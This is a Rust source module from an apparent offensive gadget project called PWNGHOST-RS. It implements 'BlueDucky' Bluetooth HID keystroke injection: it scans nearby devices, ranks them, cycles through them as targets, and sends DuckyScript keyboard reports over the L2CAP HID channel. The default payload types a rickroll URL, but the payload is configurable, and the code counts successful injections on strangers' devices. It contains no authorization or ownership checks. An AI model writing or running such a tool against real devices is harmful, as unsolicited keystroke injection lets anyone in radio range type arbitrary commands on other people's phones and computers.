//! BlueDucky: BLE HID keystroke injection for PWNGHOST-RS.
//!
//! Implements the classic BlueDucky technique (HID boot-keyboard reports
//! written to a target's L2CAP HID interrupt channel, PSM 0x11) in Rust.
//! The pure logic (HID encoding, DuckyScript parsing, target scoring,
//! state persistence) is platform-independent and unit-tested; only
//! [`inject`] touches the Bluetooth stack and is Linux-gated.
//!
//! See docs/superpowers/specs/2026-07-31-blueducky-design.md.

pub mod addr;
pub mod hid;
#[cfg(target_os = "linux")]
pub mod inject;
pub mod smart;
pub mod state;

use anyhow::Result;

/// Default state path (device). Overridable for tests via [`state::StateStore::new`].
pub const DEFAULT_STATE_PATH: &str = "/var/tmp/pwnghost/blueducky.json";

/// Blueducky CLI subcommands, shared with the pwnghost-rs binary.
#[derive(Debug, Clone, clap::Subcommand)]
pub enum BlueduckyCli {
    /// Scan for nearby Bluetooth devices and list them with scores.
    Scan,
    /// Inject the payload into the next target (scan, score, cycle, send).
    Inject,
    /// Show the current state (success counter, last action).
    Status,
}

/// Run a blueducky subcommand. Returns a process exit code.
pub async fn run_cli(cmd: &BlueduckyCli, config_path: &std::path::Path) -> Result<i32> {
    let config = config::load_config(config_path).await?;
    let store = state::StateStore::new(DEFAULT_STATE_PATH);
    let opts = PluginOpts::from_config(&config);

    match cmd {
        BlueduckyCli::Status => {
            match store.load() {
                Ok(Some(s)) => {
                    println!(
                        "success_count={} last_action={} last_target={} last_time={}",
                        s.success_count,
                        s.last_action.as_deref().unwrap_or("-"),
                        s.last_target_name
                            .as_deref()
                            .or(s.last_target_mac.as_deref())
                            .unwrap_or("-"),
                        s.last_attempt_unix.unwrap_or(0)
                    );
                }
                Ok(None) => println!("no blueducky activity yet (success_count=0)"),
                Err(e) => {
                    eprintln!("blueducky: failed to read state: {e}");
                    return Ok(1);
                }
            }
            Ok(0)
        }
        BlueduckyCli::Scan => {
            let devices = scan_targets(&opts).await?;
            if devices.is_empty() {
                println!("no Bluetooth devices found");
                return Ok(0);
            }
            let mut scored: Vec<(i32, &smart::Target)> = devices
                .iter()
                .map(|t| (smart::score(t, false), t))
                .collect();
            scored.sort_by(|a, b| b.0.cmp(&a.0));
            for (s, t) in scored {
                println!(
                    "score={s:>4} rssi={} {} {}",
                    t.rssi.map(|r| r.to_string()).unwrap_or_else(|| "-".into()),
                    t.mac,
                    t.name
                );
            }
            Ok(0)
        }
        BlueduckyCli::Inject => {
            if !opts.enabled {
                println!("blueducky: disabled ([plugins.blueducky].enabled = false), no-op");
                return Ok(0);
            }
            match inject_once(&opts, &store).await {
                Ok(()) => Ok(0),
                Err(e) => {
                    eprintln!("blueducky: {e:#}");
                    Ok(1)
                }
            }
        }
    }
}

/// Blueducky options read from `[plugins.blueducky]`.
#[derive(Debug, Clone)]
pub struct PluginOpts {
    pub enabled: bool,
    /// DuckyScript payload (default: open YouTube rickroll).
    pub payload: String,
    pub scan_seconds: u64,
    pub cooldown_secs: u64,
    pub max_targets: usize,
}

impl PluginOpts {
    pub fn from_config(config: &config::PwnConfig) -> Self {
        let opts = config
            .plugins
            .get("blueducky")
            .map(|p| p.options.clone())
            .unwrap_or_default();
        let get = |k: &str, default: &str| -> String {
            opts.get(k)
                .and_then(|v| v.as_str().map(|s| s.to_string()))
                .unwrap_or_else(|| default.to_string())
        };
        let get_u64 = |k: &str, default: u64| -> u64 {
            opts.get(k).and_then(|v| v.as_u64()).unwrap_or(default)
        };
        Self {
            enabled: config
                .plugins
                .get("blueducky")
                .map(|p| p.enabled)
                .unwrap_or(false),
            payload: get(
                "payload",
                "GUI\nDELAY 500\nSTRING https://www.youtube.com/watch?v=dQw4w9WgXcQ\nENTER",
            ),
            scan_seconds: get_u64("scan_seconds", 8),
            cooldown_secs: get_u64("cooldown_secs", 60),
            max_targets: get_u64("max_targets", 10) as usize,
        }
    }
}

/// Scan, score, pick the next target, inject, and update state.
async fn inject_once(opts: &PluginOpts, store: &state::StateStore) -> Result<()> {
    let mut st = store.load()?.unwrap_or_default();

    // Quiet the shared WiFi radio during the scan (BCM43436B0 shares one
    // PHY between WiFi and BT). Same primitive the agent's
    // RadioManager::pause_for_bt_scan uses; iface from config.
    let iface = iface_from_config().await;
    if let Some(i) = &iface {
        let _ = radio::wifi::set_link_state(i, false).await;
    }
    let scan = scan_targets(&opts).await;
    if let Some(i) = &iface {
        let _ = radio::wifi::set_link_state(i, true).await;
    }
    let devices = scan?;
    if devices.is_empty() {
        st.last_action = Some("scan-empty".into());
        st.last_error = Some("no Bluetooth devices found".into());
        store.save(&st)?;
        return Err(anyhow::anyhow!("no Bluetooth devices found"));
    }

    let ranked = smart::rank(&devices, opts.max_targets);
    let now = now_unix();
    let target = smart::pick_next(
        &ranked,
        st.cycle_index,
        opts.cooldown_secs,
        now,
        st.last_target_mac.as_deref(),
        st.last_attempt_unix,
    );
    st.cycle_index = (st.cycle_index + 1) % ranked.len().max(1);

    let reports = hid::duckyscript_to_reports(&opts.payload)
        .map_err(|e| anyhow::anyhow!("payload error: {e}"))?;

    st.last_target_mac = Some(target.mac.clone());
    st.last_target_name = Some(target.name.clone());
    st.last_action = Some("injecting".into());
    st.last_attempt_unix = Some(now);
    st.last_error = None;

    let ok = inject_target(&target.mac, &reports).await;
    match ok {
        Ok(()) => {
            st.success_count += 1;
            st.last_action = Some("rickroll".into());
            println!(
                "rickroll delivered to {} {} (total={})",
                target.mac, target.name, st.success_count
            );
        }
        Err(ref e) => {
            st.last_action = Some("failed".into());
            st.last_error = Some(format!("{e:#}"));
            eprintln!(
                "blueducky: injection to {} {} failed: {e:#}",
                target.mac, target.name
            );
        }
    }
    store.save(&st)?;
    ok.map(|_| ())
}

/// Scan nearby devices via bluetoothctl (reuses radio's scanner).
async fn scan_targets(opts: &PluginOpts) -> Result<Vec<smart::Target>> {
    let devices = radio::bluetooth::scan_devices(opts.scan_seconds).await?;
    Ok(devices
        .into_iter()
        .map(|d| smart::Target {
            mac: d.mac,
            name: d.name,
            rssi: d.rssi,
        })
        .collect())
}

async fn iface_from_config() -> Option<String> {
    match config::load_config("/etc/pwnghost/config.toml").await {
        Ok(c) => Some(c.main.iface.clone()),
        Err(_) => None,
    }
}

#[cfg(target_os = "linux")]
async fn inject_target(mac: &str, reports: &[Vec<u8>]) -> Result<()> {
    inject::inject_l2cap(mac, reports, 25).await
}

#[cfg(not(target_os = "linux"))]
async fn inject_target(_mac: &str, _reports: &[Vec<u8>]) -> Result<()> {
    Err(anyhow::anyhow!(
        "L2CAP injection requires Linux (this build is not a Linux target)"
    ))
}

fn now_unix() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}
